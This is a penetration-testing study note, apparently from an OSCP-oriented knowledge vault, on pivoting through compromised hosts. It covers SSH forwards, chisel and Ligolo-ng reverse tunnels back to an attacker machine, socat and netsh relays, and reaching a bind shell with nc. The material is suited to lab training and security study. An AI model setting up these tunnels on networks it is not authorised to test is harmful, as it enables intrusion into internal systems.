---
tags: [pivot, tool]
---
# Port Forwarding & Tunneling

> The concrete commands for SSH forwards, chisel, socat, and Windows tunneling.
> Related: [[Pivoting MOC]] · [[Proxychains and SOCKS]] · [[Reverse and Bind Shells]]

## SSH tunneling (when you have SSH creds on the pivot)
Read the flags as: **-L = pull remote→local, -R = push local→remote, -D = dynamic SOCKS.**

```bash
# LOCAL forward: reach target-B's service via YOUR localhost:8080
ssh -L 8080:10.10.20.5:80 user@pivot          # your :8080 → pivot → 10.10.20.5:80

# DYNAMIC (SOCKS proxy on your :9050) — the powerful one; use with proxychains:
ssh -D 9050 user@pivot                         # then: proxychains <tool> <B-host>

# REMOTE forward: let the pivot (which can't reach you) hit YOUR service:
ssh -R 9001:127.0.0.1:443 user@pivot           # pivot's :9001 → your :443

# Add -fN to background without a shell; -o ServerAliveInterval=60 to keep alive.
```
Reverse SOCKS when you only have a shell *from* the pivot but SSH the other way:
```bash
ssh -R 9050 user@YOUR-KALI      # from pivot → opens SOCKS on your Kali (needs an account on Kali)
```

## chisel — the OSCP workhorse (no SSH needed, works on Windows)
chisel tunnels over HTTP; you run a server on Kali and a client on the pivot. **Reverse SOCKS** is the go-to:
```bash
# On Kali (server, accepts reverse tunnels, opens SOCKS on 1080):
./chisel server -p 8000 --reverse
# On the pivot (client dials back, creates a SOCKS proxy):
./chisel client YOUR-KALI:8000 R:socks           # Linux
chisel.exe client YOUR-KALI:8000 R:socks         # Windows
# Now on Kali: SOCKS5 is on 127.0.0.1:1080 → point proxychains at it. → [[Proxychains and SOCKS]]
```
Single-port forward with chisel (e.g. bring B's 3389 to your localhost:3389):
```bash
# Kali server as above; on pivot:
./chisel client YOUR-KALI:8000 R:3389:10.10.20.5:3389
```
Transfer the right chisel binary to the pivot first (match OS/arch). → [[File Transfers]]

## socat — simple relays
```bash
# Forward pivot:1234 to internal host B:80 (run on the pivot):
socat TCP-LISTEN:1234,fork TCP:10.10.20.5:80
# Then hit pivot:1234 from Kali.
```

## Windows-native: netsh portproxy (no tools to upload)
```cmd
netsh interface portproxy add v4tov4 listenport=1234 listenaddress=0.0.0.0 connectport=80 connectaddress=10.10.20.5
netsh interface portproxy show all
:: clean up: netsh interface portproxy delete v4tov4 listenport=1234 listenaddress=0.0.0.0
:: open the firewall for the listen port if needed
```

## Ligolo-ng (modern, very clean — creates a real interface)
Ligolo gives you a `tun` interface so you can hit the far subnet *without* proxychains (normal tools, real nmap):
```bash
# Kali: ./proxy -selfcert   → then in its console: ifconfig / session / start
# Pivot agent: ./agent -connect YOUR-KALI:11601 -ignore-cert
# Add a route on Kali for the far subnet via the ligolo interface, then use tools normally.
```
Great when proxychains' TCP-only limitation bites (e.g. you want SYN scans, UDP, or full tooling).

## Double pivot
Chain tunnels: Kali → A → B → C. Set up SOCKS through A, then run a second chisel/ssh through B for C, and layer
proxychains (or use Ligolo routes). Keep notes on which local port maps to which hop.

## Reaching a bind shell through a forward
A **bind shell** on an internal or firewalled host is often easier to reach than routing a reverse connection
back out. Two common cases → [[Reverse and Bind Shells]]:
```bash
# Payload bound to the target's localhost only (127.0.0.1:4444) — forward to it, then nc your own localhost:
ssh -L 4444:127.0.0.1:4444 user@pivot          # then on Kali: nc 127.0.0.1 4444
# Deep host B listening on 4444, reached via the pivot:
ssh -L 4444:10.10.20.5:4444 user@pivot          # or chisel  R:4444:10.10.20.5:4444
```

## Pitfalls  #rabbit-hole
- Wrong forward direction (`-L` vs `-R`) — think "who initiates and who can reach whom."
- chisel/agent arch mismatch → binary won't run. Match OS+arch.
- Firewall on the pivot blocks your listen port (Windows) — open it or use reverse/outbound tunnels.
- proxychains + `nmap -sS` = broken; use `-sT -Pn`. Or switch to Ligolo for real tooling. → [[Proxychains and SOCKS]]
